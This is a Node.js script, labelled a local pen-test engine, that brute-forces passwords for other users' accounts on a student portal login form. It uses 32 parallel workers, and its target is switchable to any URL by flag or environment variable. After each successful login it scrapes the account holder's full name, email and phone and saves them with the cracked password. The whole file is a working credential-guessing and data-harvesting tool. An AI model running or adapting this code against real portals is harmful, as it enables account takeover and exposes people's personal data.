// engine.js - local pen-test engine.
// Reads the password pattern from creds.json, generates candidate credentials
// non stop, and tests each one against the target login URL. The default target
// is our own local server. Every credential that the portal accepts is saved
// in users.json.
//
// Usage: node engine.js [--target http://localhost:3000] [--events]

const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');

const PORT = Number(process.env.PORT) || (process.env.FLY_APP_NAME ? 8080 : 3000);
const args = process.argv.slice(2);
const argValue = (name) => {
  const i = args.indexOf(name);
  return i !== -1 && args[i + 1] ? args[i + 1] : '';
};
const eventsMode = args.includes('--events');
const DEFAULT_TARGET = `http://localhost:${PORT}`;
const PORTAL_BASE = (argValue('--target') || process.env.TARGET_URL || DEFAULT_TARGET).replace(
  /\/+$/,
  ''
);
const LOGIN_URL = `${PORTAL_BASE}/portal/login`;
const CREDS_FILE = path.join(__dirname, 'creds.json');
const USERS_FILE = path.join(__dirname, 'users.json');

const WORKERS = 32;
const REPORT_MS = 2000;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function emit(type, data) {
  if (!eventsMode) return;
  try {
    fs.writeSync(1, 'EVENT ' + JSON.stringify({ type, ...data }) + '\n');
  } catch {
    // Ignore write errors on a closed pipe.
  }
}

function readUsers() {
  const data = JSON.parse(fs.readFileSync(USERS_FILE, 'utf8'));
  return Array.isArray(data) ? data : [data];
}

function decodeEntities(text) {
  return text
    .replace(/&amp;/g, '&')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"')
    .replace(/&#39;|&#x27;/g, "'")
    .replace(/&nbsp;/g, ' ')
    .trim();
}

function tableField(html, label) {
  const re = new RegExp(
    `class="fieldname"[^>]*>\\s*${label}:?\\s*</td>\\s*<td[^>]*>([\\s\\S]*?)</td>`,
    'i'
  );
  const match = html.match(re);
  if (!match) return '';
  return decodeEntities(match[1].replace(/<[^>]*>/g, ' ')).replace(/\s+/g, ' ').trim();
}

const creds = JSON.parse(fs.readFileSync(CREDS_FILE, 'utf8'));
const template = String(creds.password || '');
const numeric = template.length > 0 && /^\d+$/.test(template);
const passwordLength = template.length || 6;
const guessesPerTarget = numeric ? 10 ** passwordLength : 100000;

function passwordForGuess(n) {
  if (numeric) return String(n).padStart(passwordLength, '0');
  const alphabet = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let out = '';
  for (let i = 0; i < passwordLength; i++) out += alphabet[crypto.randomInt(0, alphabet.length)];
  return out;
}

async function tryLogin(login, password) {
  try {
    const res = await fetch(LOGIN_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({
        'form.login': login,
        'form.password': password,
        camefrom: '',
        SUBMIT: 'Login',
      }).toString(),
      redirect: 'manual',
    });
    const text = await res.text();
    const cookies = res.headers.getSetCookie ? res.headers.getSetCookie() : [];
    const session = cookies.find((c) => c.startsWith('mock_session='));
    const ok =
      res.status === 200 && Boolean(session) && text.includes('You logged in as a student.');
    return { ok, cookie: session ? session.split(';')[0] : '' };
  } catch (err) {
    return { ok: false, offline: true, error: err.message };
  }
}

async function fetchProfile(login, cookie) {
  const base = `${PORTAL_BASE}/portal/students/${encodeURIComponent(login)}`;
  const out = {};
  try {
    const p = await fetch(`${base}/edit_personal`, { headers: { Cookie: cookie } });
    const html = (await p.text()).replace(/\s+/g, ' ');
    const match = html.match(/\/students\/[^/]+\/index"[^>]*>([^<]+)</);
    if (match) out.fullName = decodeEntities(match[1]);

    const h = await fetch(`${base}/index`, { headers: { Cookie: cookie } });
    const home = (await h.text()).replace(/\s+/g, ' ');
    out.email = tableField(home, 'Email');
    out.phone = tableField(home, 'Phone');
  } catch {
    // Profile details are optional. The login and password are still saved.
  }
  return out;
}

// Save a working credential in users.json (update the record or add a new one).
function saveFound(login, password, profile) {
  const list = readUsers();
  const target = login.toLowerCase();
  let user = list.find((u) => String(u.login || '').toLowerCase() === target);
  if (!user) {
    user = { login, password };
    list.push(user);
  }
  user.login = user.login || login;
  user.password = password;
  if (profile.fullName) user.fullName = profile.fullName;
  if (profile.email) user.email = profile.email;
  if (profile.phone) user.phone = profile.phone;
  user.cracked = true;
  user.crackedAt = new Date().toISOString();
  fs.writeFileSync(USERS_FILE, JSON.stringify(list, null, 2) + '\n');
  return user;
}

let targets = [];
let targetIndex = 0;
let guessNumber = 0;
let attempts = 0;
let hits = 0;
let offlineRetries = 0;
let stopping = false;
let startedAt = Date.now();
let passNumber = 1;
const foundThisPass = new Set();

function nextCandidate() {
  while (targetIndex < targets.length) {
    const login = targets[targetIndex];
    if (foundThisPass.has(login.toLowerCase())) {
      targetIndex++;
      guessNumber = 0;
      continue;
    }
    if (guessNumber >= guessesPerTarget) {
      targetIndex++;
      guessNumber = 0;
      continue;
    }
    const password = passwordForGuess(guessNumber);
    guessNumber++;
    return { login, password };
  }
  return null;
}

async function worker() {
  while (!stopping) {
    const candidate = nextCandidate();
    if (!candidate) break;

    attempts++;
    const result = await tryLogin(candidate.login, candidate.password);

    if (result.offline) {
      offlineRetries++;
      await sleep(500);
      continue;
    }

    if (result.ok) {
      hits++;
      foundThisPass.add(candidate.login.toLowerCase());
      const profile = await fetchProfile(candidate.login, result.cookie);
      const saved = saveFound(candidate.login, candidate.password, profile);
      const at = saved.crackedAt || new Date().toISOString();
      console.log(
        `\nFOUND ${saved.login || candidate.login} : ${candidate.password} -> saved to users.json (${saved.fullName || 'no name'}) [hit #${hits}]`
      );
      emit('hit', {
        login: saved.login || candidate.login,
        password: candidate.password,
        fullName: saved.fullName || '',
        email: saved.email || '',
        phone: saved.phone || '',
        at,
        attempts,
        hits,
      });
    }
  }
}

function report() {
  const seconds = Math.max(1, (Date.now() - startedAt) / 1000);
  const rate = Math.round(attempts / seconds);
  const current = targets[Math.min(targetIndex, targets.length - 1)] || '-';
  const targetPos = Math.min(targetIndex + 1, targets.length);

  emit('progress', {
    attempts,
    rate,
    target: current,
    guess: guessNumber,
    span: guessesPerTarget,
    targetIndex: targetPos,
    targetCount: targets.length,
    hits,
    offlineRetries,
    pass: passNumber,
  });

  if (eventsMode) return;

  const parts = [
    `attempts ${attempts.toLocaleString('en-US')}`,
    `rate ${rate.toLocaleString('en-US')}/s`,
    `target ${current}`,
    `guess ${guessNumber.toLocaleString('en-US')}`,
    `hits ${hits}`,
  ];
  if (offlineRetries > 0) parts.push(`offline retries ${offlineRetries}`);
  console.log('[' + parts.join(' | ') + ']');
}

async function main() {
  if (!creds.login || !creds.password) {
    console.error('creds.json must contain "login" and "password".');
    process.exit(1);
  }

  const users = readUsers();
  const own = String(creds.login).toLowerCase();
  // Target logins come from users.json. Passwords in users.json are never read.
  targets = users
    .map((u) => u.login)
    .filter((login) => login && String(login).toLowerCase() !== own);

  let loginStatus = 0;
  try {
    const probe = await fetch(LOGIN_URL);
    loginStatus = probe.status;
    await probe.text();
  } catch {
    console.error(`Cannot reach the target at ${LOGIN_URL}.`);
    console.error('Start the server first (npm start), or edit the target URL.');
    process.exit(1);
  }

  console.log('Pen-test engine');
  console.log(`Target portal : ${LOGIN_URL}`);
  console.log(
    `Password      : ${numeric ? `${passwordLength} digits, ${guessesPerTarget.toLocaleString('en-US')} guesses per login` : `${passwordLength} characters, random guesses`}`
  );
  console.log(`Target logins : ${targets.length} from users.json`);
  console.log(`Workers       : ${WORKERS}`);
  console.log('Press Ctrl+C to stop.\n');

  if (loginStatus === 404) {
    console.log(`WARNING: GET ${LOGIN_URL} returned 404. Check the target URL and login path.`);
  }

  emit('start', {
    target: LOGIN_URL,
    logins: targets.length,
    span: guessesPerTarget,
    workers: WORKERS,
  });

  const sanity = await tryLogin(creds.login, creds.password);
  if (sanity.ok) {
    console.log(`Own creds OK: ${creds.login} logged in to the local portal.`);
  } else {
    console.log(`WARNING: own creds (${creds.login}) were rejected by the local portal.`);
  }

  if (targets.length === 0) {
    console.log('No other logins in users.json to test. Nothing to do.');
    return;
  }

  startedAt = Date.now();
  const timer = setInterval(report, REPORT_MS);

  passNumber = 1;
  while (!stopping) {
    targetIndex = 0;
    guessNumber = 0;
    foundThisPass.clear();
    console.log(`\nPass ${passNumber}: testing ${targets.length} logins.`);
    emit('pass', { pass: passNumber, targetCount: targets.length });
    await Promise.all(Array.from({ length: WORKERS }, () => worker()));
    if (stopping) break;
    passNumber++;
  }

  clearInterval(timer);
}

process.on('SIGINT', () => {
  stopping = true;
  emit('stopped', { attempts, hits });
  console.log(`\nStopped. Attempts: ${attempts.toLocaleString('en-US')}. Hits saved: ${hits}.`);
  process.exit(0);
});

main().catch((err) => {
  console.error('Engine error:', err.message);
  process.exit(1);
});
